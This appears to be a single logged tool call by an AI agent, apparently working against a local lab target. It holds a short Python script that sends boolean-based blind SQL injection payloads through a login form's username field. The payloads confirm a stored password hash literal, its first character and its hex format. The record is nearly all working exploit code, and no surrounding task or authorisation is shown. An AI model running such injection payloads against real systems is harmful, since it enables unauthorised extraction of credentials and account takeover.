# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport urllib.request, urllib.parse\n\ndef q(payload):\n    data=urllib.parse.urlencode({'username':payload,'password':'xAAAAAAAA','submit':'submit'}).encode()\n    return 'password' in urllib.request.urlopen(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10).read().decode()\n\n# 复核存储哈希字面值\nprint('hash literal match:', q(\"admin' AND password='7d39307ae824e70052c0aa16816a9b16' AND '1'='1\"))\nprint('hash first char 7:', q(\"admin' AND SUBSTRING(password,1,1)='7' AND '1'='1\"))\nprint('hash is 32 hex:', q(\"admin' AND password REGEXP '^[0-9a-f]{32}$' AND '1'='1\"))\nEOF","timeout":60},"identifier":"verify_hash_literal"}
```

